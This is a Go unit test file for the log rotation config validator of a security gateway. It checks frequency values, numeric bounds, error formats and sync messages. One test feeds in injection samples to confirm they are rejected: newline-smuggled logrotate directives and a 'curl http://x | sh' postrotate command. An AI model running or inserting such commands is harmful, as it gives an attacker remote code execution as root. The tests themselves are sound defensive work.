package main

// Coverage tests for log_rotation_types.go (Phase F-91).
//
// Four functions were at 0%: ToMap, IsValidFrequency, Validate, and
// LogRotationValidationError.Error. The other six (ToJSON + 4
// DefaultXxxConfig builders + DefaultLogRotationConfig) were already
// at 100% from existing tests.
//
// REGRESSION GUARDS pinned:
//
//   - ToMap omits nil per-service config pointers and omits
//     UpdatedBy when empty -- a downstream WebSocket payload
//     consumer must NOT see explicit nulls for absent services.
//   - ToMap formats UpdatedAt as RFC3339 (the wire format that the
//     agent's parser expects -- changing this would silently break
//     agent ACK correlation).
//   - IsValidFrequency is a CASE-SENSITIVE membership check against
//     ["daily","weekly","monthly"]. "Daily" / "DAILY" are NOT valid.
//   - Validate short-circuits to nil when Enabled is false (disabled
//     configs are not validated -- operators can leave bad values in
//     a config they're not using).
//   - Validate's RetentionDays bound is [1, 365] inclusive (boundary
//     pins for both ends).
//   - Validate's MaxSizeMB bound is [1, 10240] inclusive (10GB
//     ceiling -- pinned because changing it could let an operator
//     accidentally configure a 1TB rotated logfile).
//   - LogPaths must be non-empty -- pinned because the agent silently
//     no-ops on empty paths and the validator is the only stop.
//   - LogRotationValidationError.Error returns "field: message" --
//     the exact format the HTTP layer surfaces to the UI.

import (
	"database/sql"

	"encoding/json"
	sqlmock "github.com/DATA-DOG/go-sqlmock"
	"strings"
	"testing"
	"time"
)

// =========================================================================
// LogRotationFullConfig.ToMap
// =========================================================================

func TestLogRotationFullConfig_ToMap_AllFieldsPopulated(t *testing.T) {
	t.Parallel()
	c := &LogRotationFullConfig{
		Version:   3,
		CrowdSec:  DefaultCrowdSecConfig(),
		Suricata:  DefaultSuricataConfig(),
		Privycs:   DefaultPrivycsAgentLogConfig(),
		UpdatedAt: time.Date(2026, 5, 30, 10, 0, 0, 0, time.UTC),
		UpdatedBy: "admin@example.com",
	}

	m := c.ToMap()
	if m["config_version"] != 3 {
		t.Errorf("config_version: got %v want 3", m["config_version"])
	}
	if m["updated_at"] != "2026-05-30T10:00:00Z" {
		t.Errorf("updated_at: got %v want RFC3339 form", m["updated_at"])
	}
	if m["updated_by"] != "admin@example.com" {
		t.Errorf("updated_by: got %v", m["updated_by"])
	}
	if _, ok := m["crowdsec"]; !ok {
		t.Error("expected crowdsec key in map")
	}
	if _, ok := m["suricata"]; !ok {
		t.Error("expected suricata key in map")
	}
	if _, ok := m["privycs"]; !ok {
		t.Error("expected privycs key in map")
	}
}

// REGRESSION GUARD: nil per-service configs and empty UpdatedBy must
// be OMITTED from the map, not serialized as null/"". Wire format
// fidelity for the agent's WebSocket consumer.
func TestLogRotationFullConfig_ToMap_OmitsNilAndEmpty(t *testing.T) {
	t.Parallel()
	c := &LogRotationFullConfig{
		Version:   1,
		UpdatedAt: time.Now(),
		// CrowdSec / Suricata / Privycs / UpdatedBy intentionally zero.
	}
	m := c.ToMap()
	if _, ok := m["crowdsec"]; ok {
		t.Error("crowdsec key should be omitted when nil")
	}
	if _, ok := m["suricata"]; ok {
		t.Error("suricata key should be omitted when nil")
	}
	if _, ok := m["privycs"]; ok {
		t.Error("privycs key should be omitted when nil")
	}
	if _, ok := m["updated_by"]; ok {
		t.Error("updated_by should be omitted when empty")
	}
}

// =========================================================================
// IsValidFrequency
// =========================================================================

func TestIsValidFrequency_Valid(t *testing.T) {
	t.Parallel()
	for _, f := range []string{"daily", "weekly", "monthly"} {
		if !IsValidFrequency(f) {
			t.Errorf("expected %q to be valid", f)
		}
	}
}

// REGRESSION GUARD: case-sensitive. Some logrotate dialects accept
// capitalized variants; this validator does NOT.
func TestIsValidFrequency_InvalidIncludingCase(t *testing.T) {
	t.Parallel()
	for _, f := range []string{"", "yearly", "hourly", "Daily", "DAILY", " daily", "daily "} {
		if IsValidFrequency(f) {
			t.Errorf("expected %q to be invalid", f)
		}
	}
}

// =========================================================================
// LogRotationServiceConfig.Validate
// =========================================================================

func TestValidate_DisabledShortCircuits(t *testing.T) {
	t.Parallel()
	// Disabled config with intentionally bad values -- must still pass.
	c := &LogRotationServiceConfig{Enabled: false, Frequency: "bogus", RetentionDays: -1}
	if err := c.Validate(); err != nil {
		t.Fatalf("disabled config should not validate, got %v", err)
	}
}

func TestValidate_HappyPath(t *testing.T) {
	t.Parallel()
	c := DefaultCrowdSecConfig()
	if err := c.Validate(); err != nil {
		t.Fatalf("DefaultCrowdSecConfig should validate, got %v", err)
	}
}

func TestValidate_BadFrequency(t *testing.T) {
	t.Parallel()
	c := DefaultCrowdSecConfig()
	c.Frequency = "biweekly"
	err := c.Validate()
	if err == nil || !strings.Contains(err.Error(), "frequency") {
		t.Fatalf("expected frequency error, got %v", err)
	}
}

// REGRESSION GUARD: boundary checks for RetentionDays [1, 365].
func TestValidate_RetentionDaysBoundaries(t *testing.T) {
	t.Parallel()
	base := DefaultCrowdSecConfig()

	// 1 and 365 are inclusive valid.
	for _, n := range []int{1, 30, 365} {
		c := *base
		c.RetentionDays = n
		if err := c.Validate(); err != nil {
			t.Errorf("RetentionDays=%d should pass, got %v", n, err)
		}
	}
	// 0 and 366 are invalid.
	for _, n := range []int{0, -5, 366, 1000} {
		c := *base
		c.RetentionDays = n
		err := c.Validate()
		if err == nil || !strings.Contains(err.Error(), "retention_days") {
			t.Errorf("RetentionDays=%d should fail, got %v", n, err)
		}
	}
}

// REGRESSION GUARD: boundary checks for MaxSizeMB [1, 10240].
func TestValidate_MaxSizeMBBoundaries(t *testing.T) {
	t.Parallel()
	base := DefaultCrowdSecConfig()

	for _, n := range []int{1, 500, 10240} {
		c := *base
		c.MaxSizeMB = n
		if err := c.Validate(); err != nil {
			t.Errorf("MaxSizeMB=%d should pass, got %v", n, err)
		}
	}
	for _, n := range []int{0, -1, 10241, 99999} {
		c := *base
		c.MaxSizeMB = n
		err := c.Validate()
		if err == nil || !strings.Contains(err.Error(), "max_size_mb") {
			t.Errorf("MaxSizeMB=%d should fail, got %v", n, err)
		}
	}
}

// REGRESSION GUARD: empty LogPaths slice is rejected -- pinned because
// the agent silently no-ops on empty paths and the validator is the
// only stop.
func TestValidate_EmptyLogPathsRejected(t *testing.T) {
	t.Parallel()
	c := DefaultCrowdSecConfig()
	c.LogPaths = nil
	err := c.Validate()
	if err == nil || !strings.Contains(err.Error(), "log_paths") {
		t.Fatalf("expected log_paths error, got %v", err)
	}
}

// =========================================================================
// LogRotationValidationError.Error
// =========================================================================

// REGRESSION GUARD: wire format is "field: message" -- the exact
// string the HTTP layer surfaces to the UI. Changing this would
// silently break operator-facing error labels.
func TestLogRotationValidationError_ErrorFormat(t *testing.T) {
	t.Parallel()
	e := &LogRotationValidationError{Field: "frequency", Message: "must be daily, weekly, or monthly"}
	got := e.Error()
	want := "frequency: must be daily, weekly, or monthly"
	if got != want {
		t.Errorf("got %q, want %q", got, want)
	}

	// JSON shape pinned for the API payload (errors are also returned
	// as a structured body in some endpoints).
	raw, err := json.Marshal(e)
	if err != nil {
		t.Fatalf("json.Marshal: %v", err)
	}
	if !strings.Contains(string(raw), `"field":"frequency"`) ||
		!strings.Contains(string(raw), `"message":"must be daily, weekly, or monthly"`) {
		t.Errorf("unexpected JSON shape: %s", raw)
	}
}

// Values reach /etc/logrotate.d on the site (run by root): injected lines and
// free postrotate commands are rejected, the defaults pass.
func TestLogRotationServiceConfigValidate_RejectsInjection(t *testing.T) {
	for _, d := range []*LogRotationServiceConfig{DefaultCrowdSecConfig(), DefaultSuricataConfig(), DefaultPrivycsAgentLogConfig()} {
		if err := d.Validate(); err != nil {
			t.Fatalf("default rejected: %v", err)
		}
	}
	for _, mut := range []func(*LogRotationServiceConfig){
		func(c *LogRotationServiceConfig) { c.LogPaths = []string{"/var/log/x.log\n    postrotate"} },
		func(c *LogRotationServiceConfig) { c.CreateOwner = "root\n}" },
		func(c *LogRotationServiceConfig) { c.CreateMode = "0640 root" },
		func(c *LogRotationServiceConfig) { c.PostrotateCmd = "curl http://x | sh" },
	} {
		c := DefaultCrowdSecConfig()
		mut(c)
		if err := c.Validate(); err == nil {
			t.Errorf("unsafe config accepted: %+v", c)
		}
	}
}

// The agent log settings must reach the agent: the sync message map carried
// only CrowdSec and Suricata, so the agent card never took effect.
func TestLogRotationSyncMessageToMapCarriesPrivycs(t *testing.T) {
	cfg := DefaultLogRotationConfig()
	msg := &LogRotationSyncMessage{Type: MessageTypeLogRotationConfigSync, AgentID: "a", ConfigVersion: cfg.Version,
		CrowdSec: cfg.CrowdSec, Suricata: cfg.Suricata, Privycs: cfg.Privycs}
	data := msg.ToMap()
	for _, k := range []string{"crowdsec", "suricata", "privycs"} {
		if data[k] == nil {
			t.Errorf("sync message lacks %q", k)
		}
	}
}

// A site that never saved its settings got the defaults pushed. Its ack must
// record them with the agent's note, so the page shows status and note.
func TestHandleLogRotationConfigAck_NoRowRecordsDefaultsWithNote(t *testing.T) {
	g, mock := newAdminMutateTestGateway(t)
	g.browserClients = map[*BrowserClient]bool{}
	note := "The agent logs to the systemd journal on this site; journald rotates it, no log file to rotate."
	mock.ExpectQuery(`SELECT desired_state, module_version`).WillReturnError(sql.ErrNoRows)
	mock.ExpectExec(`INSERT INTO agent_config_modules`).WillReturnResult(sqlmock.NewResult(0, 1))
	mock.ExpectExec(`apply_status_message = NULLIF`).
		WithArgs(sqlmock.AnyArg(), "agent-new", logRotationModuleName, note).
		WillReturnResult(sqlmock.NewResult(0, 1))

	g.HandleLogRotationConfigAck(&AgentConnection{ID: "agent-new"}, GatewayMessage{Data: map[string]interface{}{
		"success": true, "config_version": float64(1), "privycs_note": note,
	}})
	if err := mock.ExpectationsWereMet(); err != nil {
		t.Fatalf("defaults with note not recorded: %v", err)
	}
}
